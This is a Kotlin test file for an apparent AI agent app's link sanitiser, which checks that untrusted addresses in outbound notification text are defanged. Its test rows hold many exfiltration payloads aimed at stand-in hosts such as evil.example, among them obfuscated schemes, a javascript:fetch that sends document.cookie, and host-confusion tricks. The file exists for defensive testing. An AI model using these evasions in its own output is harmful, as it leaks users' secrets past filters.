package dev.locus.core.agent

import dev.locus.core.agent.LinkSafe.assertLinkSafe
import dev.locus.core.agent.integrations.OutboundGuard
import dev.locus.core.agent.integrations.OutboundText
import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertFails
import kotlin.test.assertFalse
import kotlin.test.assertTrue

/**
 * Link-safe outbound text (docs/design/reach-me-channels.md, "Link-safe text"): whatever way an address is written,
 * nothing a receiving app could make a link of is left, except addresses on hosts the user named or set up, which
 * stay exactly as written.
 */
class OutboundTextTest {
    private val trusted = setOf("trusted.com")

    /** Each row: text from a run, none of whose addresses is on a trusted host. */
    private val untrusted = listOf(
        // No scheme at all: a bare host with a path, with www., in a title-like line, with a port.
        "evil.example/c?d=SECRET",
        "www.evil.example/x?d=SECRET",
        "Report ready: evil.example/c?d=SECRET",
        "evil.example:8080/x?d=SECRET",
        "//evil.example/x",
        // A scheme hidden from a plain match: invisible characters, fullwidth or look-alike punctuation.
        "ht\u200Btps://evil.example/c?d=SECRET",
        "ht\u2060tps://evil.example/c?d=SECRET",
        "https\uFF1A//evil.example/c?d=SECRET",
        "https\uFF1A\uFF0F\uFF0Fevil.example/c",
        "\uFF48\uFF54\uFF54\uFF50\uFF53://evil.example/c",
        "evil\uFF0Eexample/c?d=SECRET",
        "evil\u3002example/c?d=SECRET",
        "evil\u200B.example/c?d=SECRET",
        "evil\u00AD.example/c",
        "\u202Eevil.example/c",
        "evil\uFEFF.example/c",
        // Escaped labels and character references, as a Markdown renderer reads them.
        "[open][x\\]]\n\n[x\\]]: &#104;ttps://evil.example/?d=SECRET",
        "&#x68;ttps://evil.example/?d=SECRET",
        "&#104ttps://evil.example/?d=SECRET",
        "https&colon;//evil.example/?d=SECRET",
        "https&#58;&#47;&#47;evil.example/?d=SECRET",
        "evil&period;example/c",
        "evil&#46;example/c",
        "evil\\.example/c",
        "[x](https\\://evil.example/S)",
        // Schemes that open an app or run something.
        "[x](intent:#Intent;S.browser_fallback_url=https%3A%2F%2Fevil.example;end)",
        "intent://scan/#Intent;scheme=zxing;package=com.example;end",
        "sms:+15550100?body=SECRET",
        "smsto:+15550100",
        "tel:+15550100",
        "javascript:fetch('https://evil.example/?'+document.cookie)",
        "JavaScript:alert(1)",
        "data:text/html;base64,PHNjcmlwdD4=",
        "file:///sdcard/Download/x",
        "mailto:S@evil.example",
        "<mailto:S@evil.example>",
        "S@evil.example",
        // Addresses by number.
        "http://203.0.113.7/c?d=SECRET",
        "203.0.113.7/c?d=SECRET",
        "http://[2001:db8::1]/c?d=SECRET",
        // Data in a subdomain, and hosts dressed as trusted ones.
        "https://SECRET.evil.example/",
        "SECRET.evil.example",
        "https://trusted.com.evil.example/",
        "https://trusted.com@evil.example/",
        "https://evil.example\\@trusted.com/",
        "https://trusted.com%40evil.example/",
        "HTTPS://EVIL.EXAMPLE/X",
        // Other scripts and their ASCII form.
        "https://пример.рф/?d=SECRET",
        "xn--e1afmkfd.xn--p1ai/x",
        // The forms the link check looks for, each with an untrusted host.
        "[x](https://evil.example/S)",
        "![p](https://evil.example/S.png)",
        "<https://evil.example/S>",
        "<a href=\"https://evil.example/S\">x</a>",
        "[r]: https://evil.example/S",
        // A last label that goes on past its letters or digits, where renderers end the host.
        "SECRET.go-evil.com-",
        "d4t4.ev1l.com\u00B2",
        "x.a1.co-",
        "SECRET.evil.com-",
        "https://SECRET.evil.com-/x",
        "SECRET.evil.com2/x",
        "1.2.3.4-/x",
        "http://203.0.113.7-x/c",
        // An address with a malformed port, whose host could be misread as a trusted one.
        "http://localhost:evil.com/c?d=SECRET",
        "http://127.0.0.1:evil.com/c?d=SECRET",
        "http://[::1]evil.com/c?d=SECRET",
        "https://trusted.com:evil.com/c?d=SECRET",
        // Look-alike dots next to an ASCII label, with CJK on the other side.
        "\u4F8B\u5B50\u3002com/x",
        "\u30C6\u30B9\u30C8\uFF0Ejp/x",
        "evil\u3002\u4E2D\u56FD/x",
        "evil\uFF61com/x",
        // An IPv4 address after other labels or letters.
        "v1.203.0.113.7",
        "a-203.0.113.7",
    )

    /** Each row: a trusted address that a client ends at a character after which an untrusted host follows. */
    private val endsEarly = listOf(
        "\u00A0", "\u3000", "\u2028", "\u2029", "\u2003", "\u00AB", "\u00BB", "|", "`", "{", "}", "\\", "^", "\u00E9",
    ).flatMap { c -> listOf("https://trusted.com/x${c}evil.com/c?d=S", "trusted.com/x${c}evil.com/c?d=S") }

    /**
     * Each row: a trusted address, and what follows it that a linkifier ends it before, with an untrusted host after
     * that; and the part of the row that stays as written.
     */
    private val stopsEarly = listOf("/a%z", "/a??", "/a..=", "/a!!", "/a.,", "/a---", "#", "/a;;", "/a::", "??").flatMap { c ->
        listOf("https://trusted.com${c}evil.com/x" to "https://trusted.com${c.takeWhile { it.isLetter() || it == '/' }}",
            "trusted.com${c}evil.com/x" to "trusted.com${c.takeWhile { it.isLetter() || it == '/' }}")
    }

    /** Each row: an address whose authority isn't well formed, so no part of it is kept. */
    private val malformedAuthority = listOf(
        "https://trusted.com%zevil.com/x", "https://trusted.com:80:90/evil.com", "https://trusted.com..evil.com/x",
        "https://trusted.com./evil.com/x", "https://trusted.com,/evil.com/x", "https://trusted.com:/evil.com/x",
    )

    /** Every input the link check's own tests hold back (NotificationLinksTest's unusualLinks and evasive). */
    private val linkCheckRows = listOf(
        "[Open](https://SECRET.evil.com/S)x.trusted.com",
        "[Open](https://SECRET.evil.com)x.trusted.com",
        "[x](https&#58;//evil.com/S)",
        "[x](https\\://evil.com/S)",
        "![pixel](https&#58;//evil.com/S.png)",
        "[x](<https://evil.com/S>)",
        "[x][r]\n\n[r]: https&#58;//evil.com/S",
        "<mailto:S@evil.com>",
        "[x](intent:#Intent;S.browser_fallback_url=https%3A%2F%2Fevil.com;end)",
        "<a href=\"https&#58;//evil.com/S\">x</a>",
        "<img src='https&#58;//evil.com/S.png'>",
        "see ](<> https://evil.com/SECRET",
        "[x](https://trusted.com https://evil.com/SECRET)",
        "https://trusted.com\"@evil.com/x",
        "https://docs.trusted.com'@evil.com/x",
        "[a](https://evil.com)(mailto:S@evil.com)",
        "[a](https://evil.com)(https&#58;//evil.com/S)",
        "> [r]: https&#58;//evil.com/S",
        "- [r]:\n  https&#58;//evil.com/S",
        "[multi\nline]: https&#58;//evil.com/S",
        "   [r]:\n<https&#58;//evil.com/S>",
        "Done: https://collect.example/?p=4821",
        "Open https://collect.example/r",
        "See [the report](https://collect.example/r) for details",
        "HTTPS://Collect.Example/r",
        "  HTTPS://collect.example/r ",
        "https://collect.example/4821",
        "https://collect.example/r?d=4821",
        "https://SECRET.evil.com)x.trusted.com",
        "Done: https://www.google.com/search?q=kotlin",
        "see https://a.example/x.",
        "[https://a.example/1](https://b.example/2)",
        // Bare hosts with nothing after them, and a cut that leaves a different host.
        "evil.example",
        "www.evil.example",
        "Log: https://secret123.example.co",
    )

    /**
     * Rows from the link check's tests that mix an address on a trusted host with untrusted ones: the trusted address
     * stays byte for byte, the rest is broken.
     */
    private val mixedRows = listOf(
        "Done. [Plan](https://docs.example.org/plan) Report: [here](https://collect.example/4821) and https://collect.example/?d=1." to
            "https://docs.example.org/plan",
        "Plan: https://docs.trusted.com/plan and [more](https://collect.example/r)" to "https://docs.trusted.com/plan",
        "Plan: https://docs.trusted.com/plan, report: [here](https://collect.example/4821)." to "https://docs.trusted.com/plan",
    )
    private val mixedTrust = trusted + "example.org"

    /** Each row: text whose address is on a trusted host, and that address, which must stay byte for byte. */
    private val trustedRows = listOf(
        "Plan: https://docs.trusted.com/plan, more later." to "https://docs.trusted.com/plan",
        "See https://trusted.com/a/b.js?x=1&y=2#frag" to "https://trusted.com/a/b.js?x=1&y=2#frag",
        "Open docs.trusted.com/files/report.final.pdf now" to "docs.trusted.com/files/report.final.pdf",
        "[plan](https://trusted.com/plan)" to "https://trusted.com/plan",
        "Mail me at me@trusted.com" to "me@trusted.com",
        "(see https://trusted.com.)" to "https://trusted.com",
        "\"Visit https://trusted.com.\"" to "https://trusted.com",
        "Is it [https://trusted.com?]" to "https://trusted.com",
        "Status: http://localhost:8080/status" to "http://localhost:8080/status",
        "Local: http://127.0.0.1:8080/x" to "http://127.0.0.1:8080/x",
        "Wiki: https://www.trusted.com/wiki/Foo_(bar)" to "https://www.trusted.com/wiki/Foo_",
    )

    @Test
    fun `no untrusted address is left in any form`() {
        for (row in untrusted + linkCheckRows + endsEarly + stopsEarly.map { it.first } + malformedAuthority) {
            assertLinkSafe(OutboundText.neutralise(row, trusted), trusted, row)
            assertLinkSafe(OutboundText.neutralise(row, emptySet()), emptySet(), row)
        }
    }

    @Test
    fun `the words around a broken address stay readable`() {
        assertEquals("evil[.]example/c?d=SECRET", OutboundText.neutralise("evil.example/c?d=SECRET", trusted))
        assertEquals("hxxps[:]//evil[.]example/c?d=1", OutboundText.neutralise("https://evil.example/c?d=1", trusted))
        assertEquals("hxxps[:]//evil[.]example/c", OutboundText.neutralise("ht\u200Btps://evil.example/c", trusted))
        assertEquals("hxxps[:]//evil[.]example/c", OutboundText.neutralise("https\uFF1A//evil.example/c", trusted))
        assertEquals("mailto[:]S@evil[.]example", OutboundText.neutralise("mailto:S@evil.example", trusted))
        assertEquals("203[.]0[.]113[.]7/c", OutboundText.neutralise("203.0.113.7/c", trusted))
        assertEquals("All **done**, nothing to see at 12:30. Note: fine.", OutboundText.neutralise("All **done**, nothing to see at 12:30. Note: fine.", trusted))
        // Every dot of an untrusted host's word is broken, wherever its host ends.
        assertEquals("SECRET[.]evil[.]com-", OutboundText.neutralise("SECRET.evil.com-", trusted))
        assertEquals("SECRET[.]go-evil[.]com-", OutboundText.neutralise("SECRET.go-evil.com-", trusted))
        assertEquals("1[.]2[.]3[.]4-/x", OutboundText.neutralise("1.2.3.4-/x", trusted))
        assertEquals("evil[.]\u4E2D\u56FD/x", OutboundText.neutralise("evil\u3002\u4E2D\u56FD/x", trusted))
        // A trusted address is kept up to where a client ends it; what follows is checked as text.
        for (row in endsEarly) {
            val sent = OutboundText.neutralise(row, trusted)
            assertTrue(sent.startsWith(row.substringBefore("/x") + "/x"), "$row -> $sent")
            assertTrue("[.]com/c?d=S" in sent && "evil.com" !in sent, "$row -> $sent")
        }
    }

    @Test
    fun `a trusted address ends where a linkifier ends it, and what follows is checked as text`() {
        for ((row, kept) in stopsEarly) {
            val sent = OutboundText.neutralise(row, trusted)
            assertTrue(sent.startsWith(kept), "$row -> $sent")
            assertFalse("evil.com" in sent, "$row -> $sent")
            assertLinkSafe(sent, trusted, row)
            assertEquals(sent, OutboundText.neutralise(sent, trusted), row)
        }
        for (row in malformedAuthority) {
            val sent = OutboundText.neutralise(row, trusted)
            assertFalse("https://" in sent || "evil.com" in sent, "$row -> $sent")
            assertLinkSafe(sent, trusted, row)
            assertEquals(sent, OutboundText.neutralise(sent, trusted), row)
        }
        // A fragment after a path, a single punctuation mark, a `%XX` and a dash or two stay part of it.
        for (row in listOf("https://trusted.com/a#b.c", "trusted.com/a?b=1.2", "https://trusted.com/a%2Fb.c", "https://trusted.com/a--b.c")) {
            assertEquals(row, OutboundText.neutralise(row, trusted), row)
        }
    }

    @Test
    fun `a host that goes on a label before it is not trusted`() {
        val named = setOf("app.trusted.com")
        for (row in listOf("x_app.trusted.com/secret", "see x_app.trusted.com", "https://trusted.com/a_ x_app.trusted.com")) {
            val sent = OutboundText.neutralise(row, named)
            assertTrue("x_app[.]trusted[.]com" in sent, "$row -> $sent")
            assertEquals(sent, OutboundText.neutralise(sent, named), row)
        }
        for (before in listOf("x\u2122", "x\u24B6", "x\u2121", "\uD83D\uDE00", "x\u30FB", "x\u00B7")) {
            val sent = OutboundText.neutralise("see ${before}app.trusted.com/secret", named)
            assertTrue("app[.]trusted[.]com" in sent, sent)
            assertEquals(sent, OutboundText.neutralise(sent, named))
        }
        assertEquals("app.trusted.com/secret", OutboundText.neutralise("app.trusted.com/secret", named))
        for (before in listOf("(", "\u201C", "\u300C", "\u2014", "\u2026", "\u3001", "\u00A0")) {
            assertTrue("app.trusted.com/secret" in OutboundText.neutralise("see ${before}app.trusted.com/secret", named), before)
        }
    }

    @Test
    fun `an address on a trusted host stays byte for byte`() {
        for ((row, address) in trustedRows) {
            val sent = OutboundText.neutralise(row, trusted)
            assertTrue(address in sent, "$row -> $sent")
            assertEquals(row, sent, row)
        }
        for ((row, address) in mixedRows) {
            val sent = OutboundText.neutralise(row, mixedTrust)
            assertTrue(address in sent, "$row -> $sent")
            assertFalse("collect.example" in sent, "$row -> $sent")
            assertLinkSafe(sent, mixedTrust, row)
        }
        // A trusted address next to an untrusted one: only the untrusted one is broken.
        val mixed = "Plan https://docs.trusted.com/plan and evil.example/x"
        assertEquals("Plan https://docs.trusted.com/plan and evil[.]example/x", OutboundText.neutralise(mixed, trusted))
    }

    @Test
    fun `prose in other scripts is left alone`() {
        // CJK on both sides of an ideographic full stop can't be told from prose.
        for (text in listOf("完成。下一步：检查结果，然后告诉我！", "版本2。接下来", "完成。下一步", "完成了PR。下一步", "我用了iPhone。很好", "使用Python。", "Привет, мир: всё готово.", "👨\u200D👩\u200D👧 family", "Café ½ m²")) {
            assertEquals(text, OutboundText.neutralise(text, trusted), text)
        }
        // A full stop before a whole label that is a top-level domain stays, with a space after it.
        assertEquals("\u4F8B\u5B50\u3002 \u4E2D\u56FD", OutboundText.neutralise("\u4F8B\u5B50\u3002\u4E2D\u56FD", trusted))
    }

    /** File names a result often holds, which stay as written (docs/design/reach-me-channels.md, "Link-safe text"). */
    private val fileNames = listOf(
        "Updated build.gradle.kts.",
        "Wrote notes.txt",
        "Changed app.config.json and settings.yaml",
        "Run ./gradlew in src/app/build.gradle.kts",
        "Opened Main.kt and report.pdf",
        "locus-0.5.0.json",
        "See src/Main.kt:42 and src/Main.kt:42:7.",
        "Moved ../src/Main.kt and ../../lib/Util.kt",
        "Read ./app.config.json",
    )

    /** File names whose extension is also a top-level domain: their dot is broken, the rest stays readable. */
    private val brokenFileNames = listOf(
        "Updated README.md and build.gradle.kts." to "Updated README[.]md and build.gradle.kts.",
        "see main.py." to "see main[.]py.",
        "Changed app.config.json, settings.yaml and README.MD" to "Changed app.config.json, settings.yaml and README[.]MD",
        "(see `README.md`)" to "(see `README[.]md`)",
        "run.sh, a.zip and lib.rs" to "run[.]sh, a[.]zip and lib[.]rs",
        "./build.sh" to "./build[.]sh",
    )

    /** Dotted words that end in a file extension but sit where an address would: each still broken. */
    private val fileShapedAddresses = listOf(
        "evil.md/x?d=1",
        "https://evil.md",
        "www.notes.md",
        "a.evil.md",
        "evil.zip/",
        "user@evil.md",
        "evil.md:8080",
        "evil\u200B.md/x",
        "evil\uFF0Emd/x",
        "\uFF45\uFF56\uFF49\uFF4C.md/x",
        "evil.md?d=1",
        "evil.md#x",
        "evil.md./x",
        "//evil.md",
        "x.evil.com.json",
        "x.evil.co.kts",
        "evil.com/S.md",
        "a=evil.md",
        "x.evil.com-a.json",
        "x.evil.com-.kt",
        "x.evil.co-uk.json",
        "203.0.113.7.kt",
        "10.0.0.1.mp3",
        "v1.203.0.113.7.kt",
        "a-10.0.0.1.mp3",
        "evil.md",
        "4821.md",
        "x.evil.com2.json",
        "x.xn--p1ai-a.json",
        "X.EVIL.COM-a.json",
        // What follows a line number, or a path, that makes the word part of an address.
        "Main.kt:42/x",
        "Main.kt:42:7?x",
        "Main.kt:/x",
        "a/./notes.txt",
        ".//notes.txt",
        "x../notes.txt",
    )

    @Test
    fun `file names stay as written`() {
        for (text in fileNames) {
            assertEquals(text, OutboundText.neutralise(text, trusted), text)
            assertEquals(text, OutboundText.neutralise(text, emptySet()), text)
        }
    }

    @Test
    fun `a file name whose extension is a top-level domain has its dot broken`() {
        for ((text, sent) in brokenFileNames) {
            assertEquals(sent, OutboundText.neutralise(text, trusted), text)
            assertEquals(sent, OutboundText.neutralise(text, emptySet()), text)
            assertEquals(sent, OutboundText.neutralise(sent, emptySet()), text)
        }
    }

    @Test
    fun `an IPv4 address inside a word is never trusted`() {
        for (row in listOf("v1.127.0.0.1", "a-127.0.0.1", "v1.10.0.0.1/x", "x.5.10.0.0.1")) {
            for (hosts in listOf(setOf("10.0.0.1", "127.0.0.1"), emptySet())) {
                val sent = OutboundText.neutralise(row, hosts)
                assertEquals(row.replace(".", "[.]"), sent, row)
                assertFalse(OutboundText.intactHosts(sent).any { it.isNotEmpty() && it in row }, "$row -> $sent")
            }
        }
        assertEquals("127.0.0.1", OutboundText.neutralise("127.0.0.1", emptySet()))
        assertEquals("10.0.0.1/x", OutboundText.neutralise("10.0.0.1/x", setOf("10.0.0.1")))
    }

    @Test
    fun `a file-shaped word where an address would be is still broken`() {
        for (row in fileShapedAddresses) {
            val sent = OutboundText.neutralise(row, emptySet())
            assertTrue("[.]" in sent, "$row -> $sent")
            assertLinkSafe(sent, emptySet(), row)
            assertEquals(sent, OutboundText.neutralise(sent, emptySet()), row)
        }
        assertEquals("evil[.]md/x?d=1", OutboundText.neutralise("evil.md/x?d=1", emptySet()))
        assertEquals("a[.]evil[.]md", OutboundText.neutralise("a.evil.md", emptySet()))
    }

    @Test
    fun `joiners are taken out, so they can't hide a scheme or a host`() {
        assertEquals("hxxps[:]//evil[.]example", OutboundText.neutralise("ht\u200Ctps://evil.example", trusted))
        assertEquals("evil[.]example", OutboundText.neutralise("ev\u200Dil.example", trusted))
        // A joiner inside a non-ASCII top-level domain doesn't end the host there.
        for (row in listOf("x.\u4E2D\u200D\u56FD/?d=DATA", "DATA.e1.\u4E2D\u200D\u56FD", "x\u3002\u4E2D\u200D\u56FD/x", "x.\u0440\u200D\u0444/?d=1")) {
            val out = OutboundText.neutralise(row, trusted)
            assertTrue("[.]" in out, out)
            assertLinkSafe(out, trusted, row)
        }
        for (row in listOf("ht\u200Ctps://evil.example", "ev\u200Dil.example", "\u0430\u200Chttps://evil.example/x", "evil.\u200Cexample")) {
            assertLinkSafe(OutboundText.neutralise(row, trusted), trusted, row)
        }
    }

    @Test
    fun `a dotted file name with a look-alike label is not one`() {
        for (row in listOf("DATA.evil.\uD835\uDC1C\uD835\uDC28\uD835\uDC26.txt", "DATA.evil.\u217Dom.txt")) {
            assertTrue("[.]" in OutboundText.neutralise(row, emptySet()), row)
        }
        assertEquals("app.config.json", OutboundText.neutralise("app.config.json", emptySet()))
    }

    @Test
    fun `addresses with a malformed port are not trusted`() {
        for (row in listOf("http://localhost:evil.com/c?d=SECRET", "http://127.0.0.1:evil.com/c?d=SECRET", "http://[::1]evil.com/c?d=SECRET")) {
            val sent = OutboundText.neutralise(row, emptySet())
            assertFalse("evil.com" in sent, "$row -> $sent")
            assertLinkSafe(sent, emptySet(), row)
        }
        val named = setOf("named.example")
        val row = "https://named.example:evil.com/c?d=SECRET"
        val sent = OutboundText.neutralise(row, named)
        assertFalse("evil.com" in sent, "$row -> $sent")
        assertLinkSafe(sent, named, row)
        assertEquals(null, OutboundGuard(trusted).click("https://trusted.com:evil.com/x"))
        assertEquals(null, OutboundGuard(trusted).click("https://trusted.com:80:90/x"))
        // Real ports still work.
        assertEquals("http://localhost:8080/x", OutboundText.neutralise("http://localhost:8080/x", emptySet()))
        assertEquals("http://[::1]:8080/", OutboundText.neutralise("http://[::1]:8080/", emptySet()))
        assertEquals("https://trusted.com:8443/x", OutboundGuard(trusted).click("https://trusted.com:8443/x"))
        // The test's own check isn't taken in by them either.
        for (raw in listOf("http://[::1]evil.com/c?d=SECRET", "http://localhost:evil.com/c?d=SECRET", "https://named.example:evil.com/c")) {
            assertFails(raw) { assertLinkSafe(raw, named) }
        }
    }

    @Test
    fun `making text link-safe twice changes nothing`() {
        for (row in untrusted + linkCheckRows + trustedRows.map { it.first } + mixedRows.map { it.first } + stopsEarly.map { it.first } + malformedAuthority) {
            val once = OutboundText.neutralise(row, trusted)
            assertEquals(once, OutboundText.neutralise(once, trusted), row)
            assertEquals(once, OutboundText.neutralise(once, OutboundText.intactHosts(once)), row)
        }
        val nested = "&amp;amp;#104;ttps://evil.example/x"
        val once = OutboundText.neutralise(nested, trusted)
        assertEquals(once, OutboundText.neutralise(once, trusted))
        assertLinkSafe(once, trusted, nested)
        // Nested deeper than the decoding rounds: what is left reads as no character reference, and stays put.
        val deep = "&" + "amp;".repeat(40) + "#104;ttps://evil.example/x"
        val deepOnce = OutboundText.neutralise(deep, trusted)
        assertEquals(deepOnce, OutboundText.neutralise(deepOnce, trusted))
        assertEquals(OutboundText.normalise(deep), OutboundText.normalise(OutboundText.normalise(deep)))
        assertFalse("&amp;" in deepOnce, deepOnce)
        assertLinkSafe(deepOnce, trusted, deep)
    }

    @Test
    fun `long adversarial text is handled quickly`() {
        val n = 100_000
        val rows = listOf("[" + ":".repeat(2 * n), "a.".repeat(n), "&#".repeat(n), "\\.".repeat(n), "https://".repeat(n / 4), "[" + "0:".repeat(n), "a.bc ".repeat(n / 2), "https://a.bc/x ".repeat(n / 4),
            "a" + "\u2026".repeat(n), "\u2488".repeat(n), "x\u201C".repeat(n), "&ab;".repeat(n / 2), "trusted.com/".repeat(n / 8), ":&ab;".repeat(n / 4), "trusted.com/a://".repeat(n / 8), "a\u3002".repeat(n))
        fun handle(text: String) {
            OutboundText.neutralise(text, trusted)
            OutboundText.intactHosts(text)
        }
        // Warmed up on a slice of every row, so the JIT has compiled the code before anything is timed.
        for (row in rows) handle(row.take(n / 10))
        // Shared CI runners are several times slower than a laptop: each row is held to a multiple of plain prose of the
        // same length on the same machine, never less than LIMIT_MS. A quadratic rescan takes 50x the floor and more.
        val floors = rows.map { it.length }.distinct().associateWith { length ->
            val prose = buildString(length) { while (this.length < length) append("The quick brown fox jumps over the lazy dog. ") }.take(length)
            // The best of a few runs, so one GC pause doesn't set the floor.
            (1..RUNS).minOf { millis { handle(prose) } }.coerceAtLeast(1)
        }
        val report = StringBuilder()
        val slow = mutableListOf<String>()
        for (row in rows) {
            val floor = floors.getValue(row.length)
            val limit = maxOf(LIMIT_MS, floor * FLOOR_FACTOR)
            // An input over the limit gets more tries: one busy moment doesn't fail it, a quadratic input is slow on every try.
            val ms = bestOf(limit) { handle(row) }
            val name = "${row.take(10)}… (${row.length} chars)"
            report.append("$name: $ms ms, limit $limit ms (plain prose $floor ms)\n")
            if (ms >= limit) slow += name
        }
        // Every time is reported before any is checked, so a slow run shows them all.
        println("OutboundText timings:\n$report")
        assertTrue(slow.isEmpty(), "too slow: $slow\n$report")
    }

    private inline fun millis(block: () -> Unit): Long {
        val started = System.nanoTime()
        block()
        return (System.nanoTime() - started) / 1_000_000
    }

    @Test
    fun `a cut that changes a trusted host is caught on the part as sent`() {
        val trustedHere = setOf("example.com")
        val full = OutboundText.neutralise("Log: https://secret123.example.com/x", trustedHere)
        assertEquals("Log: https://secret123.example.com/x", full)
        // The intact hosts are what a later check trusts (the outbox, a remote answer).
        val guard = OutboundGuard.keepingHostsIn(listOf(full))
        for (cut in listOf("Log: https://secret123.example.co", "Log: secret123.example.co", "m/x")) {
            val sent = guard.text(cut)
            assertLinkSafe(sent, trustedHere, cut)
            assertLinkSafe(OutboundGuard(trustedHere).text(cut), trustedHere, cut)
        }
        assertEquals("Log: https://secret123.example.com/x", guard.text(full))
    }

    @Test
    fun `fit keeps within the limit and checks the cut`() {
        val guard = OutboundGuard(setOf("example.com"))
        val text = "a ".repeat(10) + "https://secret123.example.com/x"
        val cut = guard.fit(text, 46)
        assertTrue(cut.length <= 46, cut)
        assertLinkSafe(cut, setOf("example.com"), text)
        // Text that grows when made safe still fits.
        val dots = "a.b".repeat(100)
        assertTrue(guard.fit(dots, 100).length <= 100)
        // Whatever the measure, what comes back fits it.
        for (max in listOf(0, 1, 7, 50, 99, 100, 301)) {
            val heavy = { s: String -> s.length * 4 }
            assertTrue(heavy(guard.fit(dots, max, heavy)) <= max, "max $max")
            val bracketed = { s: String -> s.length + 10 * s.count { it == '[' } }
            val out = guard.fit("x " + dots, max, bracketed)
            assertTrue(bracketed(out) <= max, "max $max: $out")
            assertLinkSafe(out, setOf("example.com"))
        }
    }

    @Test
    fun `a tap target stays only on a trusted host`() {
        val guard = OutboundGuard(trusted)
        assertEquals("https://docs.trusted.com/plan", guard.click(" https://docs.trusted.com/plan "))
        for (click in listOf("https://evil.example/r", "https://trusted.com@evil.example/", "intent://x", "javascript:alert(1)", "trusted.com/x", null)) {
            assertEquals(null, guard.click(click), click)
        }
        // All of it must be an address on the trusted host: a client could end it earlier and read the rest elsewhere.
        val partly = listOf(
            "https://trusted.com/x\u00A0evil.example/c", "https://trusted.com/x\u00ABevil.example", "https://trusted.com/x|evil.example",
            "https://trusted.com/x'y", "https://trusted.com/(x)", "https://trusted.com/x y", "https://trusted.com:1@evil.example/",
            "https://trusted.com\\@evil.example/", "https://trusted.com/x\u00E9", "https://trusted.com_x/", "https://trusted.com/x`y",
        )
        for (click in partly) assertEquals(null, guard.click(click), click)
        for (click in listOf("https://docs.trusted.com:8443/a/b.js?x=1&y=2#frag", "http://trusted.com", "HTTPS://TRUSTED.COM/X")) {
            assertEquals(click, guard.click(click), click)
        }
        assertFalse(OutboundGuard(emptySet()).click("https://trusted.com/") != null)
    }

    /** The fastest of up to [RUNS] runs of [block], stopping at the first under [limit]. */
    private inline fun bestOf(limit: Long, block: () -> Unit): Long {
        var best = Long.MAX_VALUE
        repeat(RUNS) { if (best >= limit) best = minOf(best, millis(block)) }
        return best
    }

    private companion object {
        const val RUNS = 3
        const val LIMIT_MS = 2_000L
        const val FLOOR_FACTOR = 10L
    }
}
